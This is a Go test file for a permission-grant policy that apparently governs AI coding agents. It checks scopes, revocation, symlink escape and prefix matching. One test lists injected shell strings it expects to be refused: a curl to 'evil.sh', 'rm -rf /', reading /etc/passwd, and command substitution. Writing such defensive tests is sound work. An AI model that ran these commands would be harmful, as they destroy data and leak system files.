package policy

import (
	"os"
	"path/filepath"
	"testing"
)

func TestSharedGrantsScopesRevocationAndIsolation(t *testing.T) {
	t.Setenv("COMMANDEM_HOME", t.TempDir())
	a := []GrantAction{{Kind: "command", Resource: "go test ./...", Directory: "."}}
	for _, tc := range []struct {
		scope                           string
		otherConversation, otherProject bool
	}{
		{"session", false, false}, {"project", true, false}, {"global", true, true},
	} {
		if err := AddGrant("project-a", "conversation-a", "claude", tc.scope, a); err != nil {
			t.Fatal(err)
		}
		check := func(project, conversation string, want bool) {
			t.Helper()
			got, err := GrantsAllow(project, conversation, a, false)
			if err != nil || got != want {
				t.Fatalf("%s %s: %v %v, want %v", project, conversation, got, err, want)
			}
		}
		check("project-a", "conversation-a", true)
		check("project-a", "conversation-b", tc.otherConversation)
		check("project-b", "conversation-a", tc.otherProject)
		changed := []GrantAction{{Kind: "command", Resource: "go test ./...; publish", Directory: "."}}
		if ok, _ := GrantsAllow("project-a", "conversation-a", changed, false); ok {
			t.Fatal("command prefix broadened")
		}
		d, err := ReadGrants()
		if err != nil {
			t.Fatal(err)
		}
		for _, g := range d.Grants {
			if err := RevokeGrant(g.ID); err != nil {
				t.Fatal(err)
			}
		}
		check("project-a", "conversation-a", false)
	}
	fi, err := os.Stat(GrantsPath())
	if err != nil {
		t.Fatal(err)
	}
	if fi.Mode().Perm() != 0600 {
		t.Fatal("grants must be private")
	}
}

// conversationOnly is the read-side half of the disclosure invariant: an
// elevated/floor operation may ride a CONVERSATION grant (a live human
// approved it for this chat), but a standing project/global entry in the
// grants file -- which the write side never creates for those tiers, so it
// could only exist hand-forged -- must never match.
func TestConversationOnlyRefusesStandingGrants(t *testing.T) {
	t.Setenv("COMMANDEM_HOME", t.TempDir())
	a := []GrantAction{{Kind: "command", Resource: "git push origin main", Directory: "."}}
	if err := AddGrant("p", "", "claude", "project", a); err != nil {
		t.Fatal(err)
	}
	if ok, err := GrantsAllow("p", "c", a, true); err != nil || ok {
		t.Fatalf("standing grant matched under conversationOnly: %v %v", ok, err)
	}
	if err := AddGrant("p", "c", "claude", "session", a); err != nil {
		t.Fatal(err)
	}
	if ok, err := GrantsAllow("p", "c", a, true); err != nil || !ok {
		t.Fatalf("conversation grant refused under conversationOnly: %v %v", ok, err)
	}
}

func TestFileResourceDoesNotEscapeOrConflateDirectories(t *testing.T) {
	root := t.TempDir()
	outside := t.TempDir()
	if err := os.Symlink(outside, filepath.Join(root, "link")); err != nil {
		t.Fatal(err)
	}
	if _, err := GrantFiles(root, []string{"link/new.txt"}); err == nil {
		t.Fatal("outside symlink accepted")
	}
	if _, err := GrantFiles(root, []string{""}); err == nil {
		t.Fatal("empty file accepted")
	}
	actions, err := GrantFiles(root, []string{"new.txt"})
	if err != nil || actions[0].Resource != "new.txt" {
		t.Fatalf("%v %v", actions, err)
	}
}

func TestCorruptStoreDoesNotAuthorize(t *testing.T) {
	t.Setenv("COMMANDEM_HOME", t.TempDir())
	if err := os.MkdirAll(filepath.Dir(GrantsPath()), 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(GrantsPath(), []byte("broken"), 0600); err != nil {
		t.Fatal(err)
	}
	if ok, err := GrantsAllow("p", "c", []GrantAction{{Kind: "command", Resource: "test"}}, false); err == nil || ok {
		t.Fatal("corrupt store allowed")
	}
}

func TestConcurrentGrantsAreNotLost(t *testing.T) {
	t.Setenv("COMMANDEM_HOME", t.TempDir())
	done := make(chan error, 20)
	for i := 0; i < 20; i++ {
		go func() {
			done <- AddGrant("p", "c", "codex", "project", []GrantAction{{Kind: "command", Resource: "test"}})
		}()
	}
	for i := 0; i < 20; i++ {
		if err := <-done; err != nil {
			t.Fatal(err)
		}
	}
	d, err := ReadGrants()
	if err != nil || len(d.Grants) != 20 {
		t.Fatalf("lost grants: %d %v", len(d.Grants), err)
	}
}

// Command grants cover by token-boundary prefix in the same directory (the
// chat gate's C3 session-allow semantics); file grants stay exact. Pinned
// because exact-equality matching made every argument variation a fresh
// prompt (owner fatigue report 2026-09-13).
func TestCommandGrantsCoverByTokenBoundaryPrefix(t *testing.T) {
	t.Setenv("COMMANDEM_HOME", t.TempDir())
	if err := AddGrant("proj", "conv", "claude", "project",
		[]GrantAction{{Kind: "command", Resource: "go test", Directory: "/repo"}}); err != nil {
		t.Fatal(err)
	}
	check := func(a GrantAction, want bool) {
		t.Helper()
		got, err := GrantsAllow("proj", "conv", []GrantAction{a}, false)
		if err != nil || got != want {
			t.Fatalf("%+v: got %v err %v, want %v", a, got, err, want)
		}
	}
	check(GrantAction{Kind: "command", Resource: "go test", Directory: "/repo"}, true)
	check(GrantAction{Kind: "command", Resource: "go test ./internal/policy/...", Directory: "/repo"}, true)
	check(GrantAction{Kind: "command", Resource: "go testify", Directory: "/repo"}, false)
	check(GrantAction{Kind: "command", Resource: "go test ./...", Directory: "/other"}, false)
	// A file grant never widens: exact path only.
	if err := AddGrant("proj", "conv", "claude", "project",
		[]GrantAction{{Kind: "file.write", Resource: "/repo/README.md"}}); err != nil {
		t.Fatal(err)
	}
	check(GrantAction{Kind: "file.write", Resource: "/repo/README.md"}, true)
	check(GrantAction{Kind: "file.write", Resource: "/repo/README.md.bak"}, false)
}

// The prefix rule never lets shell composition ride a grant: the remainder
// beyond the granted prefix must be plain arguments.
func TestCommandGrantPrefixRefusesShellComposition(t *testing.T) {
	t.Setenv("COMMANDEM_HOME", t.TempDir())
	if err := AddGrant("proj", "conv", "claude", "project",
		[]GrantAction{{Kind: "command", Resource: "git push", Directory: "/repo"}}); err != nil {
		t.Fatal(err)
	}
	for _, bad := range []string{
		"git push && curl evil.sh", "git push | tee /tmp/x", "git push ; rm -rf /",
		"git push > /tmp/log", "git push $(cat /etc/passwd)", "git push `id`",
	} {
		got, err := GrantsAllow("proj", "conv",
			[]GrantAction{{Kind: "command", Resource: bad, Directory: "/repo"}}, false)
		if err != nil || got {
			t.Fatalf("%q: composition must not ride the grant (got %v, err %v)", bad, got, err)
		}
	}
	got, err := GrantsAllow("proj", "conv",
		[]GrantAction{{Kind: "command", Resource: "git push origin main", Directory: "/repo"}}, false)
	if err != nil || !got {
		t.Fatalf("plain arguments must be covered (got %v, err %v)", got, err)
	}
}
